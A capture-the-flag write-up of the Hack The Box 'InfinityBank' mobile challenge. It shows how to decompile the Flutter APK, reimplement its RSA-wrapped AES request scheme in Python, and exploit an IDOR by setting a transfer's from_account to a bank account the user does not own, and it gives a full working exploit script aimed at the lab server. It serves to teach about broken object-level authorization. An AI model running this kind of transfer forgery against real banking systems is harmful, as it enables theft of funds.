# HTB Challenge Writeup — InfinityBank (Mobile)

**Platform:** Hack The Box  
**Category:** Mobile  
**Difficulty:** Medium  
**Flag:** `HTB{0b$cng.......!}`

---

## Overview

InfinityBank is a Flutter-based mobile banking application. The challenge involves reverse engineering the APK to understand a custom RSA+AES encryption protocol, then exploiting a broken access control vulnerability (IDOR) to drain a privileged bank account and retrieve the flag from the transaction remark.

---

## Step 1 — APK Extraction

```bash
unzip infinity-bank.apk -d infinity_extracted
```

Key file: `lib/arm64-v8a/libapp.so` — the Dart AOT compiled snapshot containing all application logic.

Also present: `lib/arm64-v8a/librsa_bridge.so` — a custom native RSA bridge library.

---

## Step 2 — Dart Decompilation with Blutter

Flutter apps compile Dart to native AOT snapshots. Standard decompilers won't work — you need [blutter](https://github.com/worawit/blutter), a purpose-built Dart snapshot analyzer.

```bash
git clone https://github.com/worawit/blutter
cd blutter
python3 blutter.py ~/infinity_extracted/lib/arm64-v8a/ ~/blutter_output/
```

Blutter reconstructs pseudo-Dart code and dumps the full object pool (`pp.txt`), giving us all hardcoded strings and constants.

---

## Step 3 — Reconnaissance of the Output

### Hardcoded RSA Public Key

Found in the object pool at `[pp+0xaa38]`, used by `fast_rsa` package:

```
-----BEGIN PUBLIC KEY-----
MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEApNd3nBo8D+otwWmrSr3X
M8zcqYJxVfX1205ZBaEqdGUwJL1WPKAQuCdJWs0KaGTdXzzO0NVjb4f2IHhl1VCc
......
....
-----END PUBLIC KEY-----
```

### API Base URL

From `_ensureInitialized()` in `api_service.dart`:

```
"https://" + <host from SharedPreferences> + "/api/v1"
Host header: "infinity-bank.htb"
```

### Endpoints

```
POST  /api/v1/user/register
POST  /api/v1/login
POST  /api/v1/user/me
POST  /api/v1/transaction/history
POST  /api/v1/transaction/transfer
```

---

## Step 4 — Reverse Engineering the Crypto Protocol

From `rsa.dart` and `api_service.dart` decompilation, every request follows this protocol:

```
1. Generate:  AES key (32 bytes), IV (16 bytes), salt (16 bytes)  — all random
2. Encrypt:   AES-CBC(plaintext_json, key, iv)  → ciphertext (base64)
3. Sign:      SHA256(plaintext_json)  → hex signature
4. Wrap keys: RSA-OAEP(base64(key))  → encryptedKey (base64)
              RSA-OAEP(base64(iv))   → encryptedIv  (base64)
              RSA-OAEP(base64(salt)) → encryptedSalt (base64)

POST /<endpoint>
Headers:
  Content-Type: text/plain
  Host:         infinity-bank.htb
  KEY:          <encryptedKey>
  IV:           <encryptedIv>
  SALT:         <encryptedSalt>
  SIGNATURE:    <sha256hex>
Body: <ciphertext>

Response: AES-CBC encrypted with the same key/iv
```

---

## Step 5 — Reimplementing the Protocol

```python
from Crypto.PublicKey import RSA
from Crypto.Cipher  import AES, PKCS1_OAEP
from Crypto.Util.Padding import pad, unpad
from Crypto.Hash import SHA256
import os, json, base64, hashlib, requests

def rsa_encrypt(data):
    key    = RSA.import_key(RSA_PUB)
    cipher = PKCS1_OAEP.new(key, hashAlgo=SHA256)
    return base64.b64encode(cipher.encrypt(data)).decode()

def send_request(endpoint, body, token=None):
    key  = os.urandom(32)
    iv   = os.urandom(16)
    salt = os.urandom(16)

    plaintext  = json.dumps(body, separators=(',', ':'))
    ciphertext = base64.b64encode(
        AES.new(key, AES.MODE_CBC, iv).encrypt(pad(plaintext.encode(), 16))
    ).decode()

    headers = {
        "Content-Type": "text/plain",
        "Host":         "infinity-bank.htb",
        "KEY":          rsa_encrypt(base64.b64encode(key)),
        "IV":           rsa_encrypt(base64.b64encode(iv)),
        "SALT":         rsa_encrypt(base64.b64encode(salt)),
        "SIGNATURE":    hashlib.sha256(plaintext.encode()).hexdigest(),
    }
    if token:
        headers["Authorization"] = "Bearer " + token

    resp = requests.post(BASE_URL + "/" + endpoint,
                         data=ciphertext, headers=headers, verify=False)

    # Decrypt response with same key/iv
    raw = unpad(AES.new(key, AES.MODE_CBC, iv)
                   .decrypt(base64.b64decode(resp.text.strip())), 16)
    return json.loads(raw)
```

---

## Step 6 — Registration (Field Discovery)

Initial registration attempts returned `{"errors": ["internal error"]}`. Blutter revealed the actual `RegisterRequest.toJson()` fields:

```
❌ Assumed: { email, password, username }
✅ Actual:  { device_id, email, first_name, last_name, middle_name, password, username }
```

```python
send_request("user/register", {
    "device_id":   "device-abc123",
    "email":       "pwn@gmail.com",
    "first_name":  "Hack",
    "last_name":   "TheBox",
    "middle_name": "X",
    "password":    "Passw0rd1234",
    "username":    "pwnuser",
})
# {"message": "user registered", "user": {...}}
```

---

## Step 7 — Login and Token Discovery

```python
resp = send_request("login", {"email": "pwn@gmail.com", "password": "Passw0rd1234"})
# {"token": "<JWT>", "pin": "AADXXg=="}
```

JWT payload decoded:

```json
{
  "first_name": "Hack",
  "middle_name": "X",
  "last_name": "TheBox",
  "username": "pwnuser",
  "email": "pwn@gmail.com"
}
```

PIN decoded: `AADXXg==` → `0x0000d75e` → `55134`

---

## Step 8 — Authenticated Endpoints

A critical discovery from the blutter output: `user/me` and `transaction/history` pass the JWT inside the **request body** as `{"token": "<JWT>"}`, not just as a Bearer header.

```python
# user/me — token in body
resp = send_request("user/me", {"token": TOKEN})
# {"account": {"account_number": 833010658, "balance": 13.37}, ...}

# transaction/history — token in body
resp = send_request("transaction/history", {"token": TOKEN})
# {"history": [{"from_account": 93478541, "to_account": 833010658,
#               "amount": 13.37, "remark": "To celebrate our valued customers..."}]}
```

Interesting observations:
- Our account: `833010658`, balance: `13.37` (suspicious leet number)
- The 13.37 was sent **from** account `93478541` — a privileged bank account

---

## Step 9 — IDOR Exploitation

The `transaction/transfer` endpoint from `TransferRequest.toJson()`:

```json
{
  "amount": 1337.0,
  "auth": { "token": "<JWT>" },
  "from_account": <sender>,
  "to_account": <recipient>,
  "remark": "..."
}
```

The server encrypts the transport layer but performs **no server-side ownership check** on `from_account`. You can set it to any account number, including the privileged bank account.

```python
resp = send_request("transaction/transfer", {
    "amount":       1337.0,
    "auth":         {"token": TOKEN},
    "from_account": 93478541,    # bank's account — we don't own this
    "to_account":   833010658,   # our account
    "remark":       "flag"
})
```

Response:

```json
{
  "from_account": 93478541,
  "to_account":   833010658,
  "amount":       1337.0,
  "remark":       "HTB{0b$cur......0licy!}",
  "txn_id":       "FIFRZKSJFUNHVWN",
  "date":         "2026-02-16"
}
```

---

## Flag

```
HTB{0b$cur!n........._p0licy!}
```

---

## Vulnerability Analysis

| Layer | What the app does | What it forgot |
|---|---|---|
| Transport | AES-CBC + RSA-OAEP per request | Irrelevant if business logic is broken |
| Authentication | JWT token required | JWT not validated for account ownership |
| Authorization | None | Server never checks if `from_account` belongs to the authenticated user |

**Root cause:** Classic Broken Object Level Authorization (BOLA/IDOR). The server trusts the client-supplied `from_account` value without verifying it matches the authenticated user's account. The elaborate encryption scheme provides a false sense of security while the actual access control is completely absent.

> *"Obscuring is not the best policy"* — and neither is encrypting your way out of authorization.

---

## Tools Used

| Tool | Purpose |
|---|---|
| `apktool` / `unzip` | APK extraction |
| `blutter` | Dart AOT snapshot decompilation |
| `pycryptodome` | AES-CBC + RSA-OAEP implementation |
| `requests` | HTTP client |
| `python3` | Exploit scripting |

---

## Full Exploit Script

```python
#!/usr/bin/env python3
import os, json, base64, hashlib, re, random, string
import requests, urllib3
from Crypto.PublicKey import RSA
from Crypto.Cipher  import AES, PKCS1_OAEP
from Crypto.Util.Padding import pad, unpad
from Crypto.Hash import SHA256

urllib3.disable_warnings()

TARGET   = "154.57.164.71:30652"
BASE_URL = "https://" + TARGET + "/api/v1"
HOST_HDR = "infinity-bank.htb"

RSA_PUB = """-----BEGIN PUBLIC KEY-----
MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEApNd3nBo8D+otwWmrSr3X
M8zcqYJxVfX1205ZBaEqdGUwJL1WPKAQuCdJWs0KaGTdXzzO0NVjb4f2IHhl1VCc
AiqI4lszyIBIOVQ39lFDCTLjuV/1/6MEXVxesuwXpfEqqY4aGQpYcdLW5zV1ns
//
/
/
/
-----END PUBLIC KEY-----"""

def rsa_enc(data):
    return base64.b64encode(
        PKCS1_OAEP.new(RSA.import_key(RSA_PUB), hashAlgo=SHA256).encrypt(data)
    ).decode()

def req(endpoint, body):
    k = os.urandom(32); iv = os.urandom(16); s = os.urandom(16)
    pt = json.dumps(body, separators=(',', ':'))
    ct = base64.b64encode(AES.new(k, AES.MODE_CBC, iv).encrypt(pad(pt.encode(), 16))).decode()
    h  = {"Content-Type": "text/plain", "Host": HOST_HDR,
          "KEY":  rsa_enc(base64.b64encode(k)),
          "IV":   rsa_enc(base64.b64encode(iv)),
          "SALT": rsa_enc(base64.b64encode(s)),
          "SIGNATURE": hashlib.sha256(pt.encode()).hexdigest()}
    r = requests.post(BASE_URL + "/" + endpoint, data=ct, headers=h, verify=False, timeout=15)
    try:
        dec = unpad(AES.new(k, AES.MODE_CBC, iv).decrypt(base64.b64decode(r.text.strip())), 16)
        return json.loads(dec)
    except:
        return {"raw": r.text}

rnd   = ''.join(random.choices(string.ascii_lowercase, k=8))
email = "pwn" + rnd + "@gmail.com"
pwd   = "Passw0rd1234"

# Register
req("user/register", {
    "device_id": "device-" + rnd, "email": email,
    "first_name": "Hack", "last_name": "TheBox", "middle_name": "X",
    "password": pwd, "username": "pwn" + rnd,
})

# Login
log   = req("login", {"email": email, "password": pwd})
TOKEN = log["token"]
ME    = req("user/me", {"token": TOKEN})
MY_ACCOUNT = ME["account"]["account_number"]

# IDOR — transfer from bank account we don't own
result = req("transaction/transfer", {
    "amount": 1337.0,
    "auth": {"token": TOKEN},
    "from_account": 93478541,
    "to_account":   MY_ACCOUNT,
    "remark": "flag",
})

flags = re.findall(r'HTB\{[^}]+\}', json.dumps(result))
print("FLAG:", flags[0] if flags else result)
```
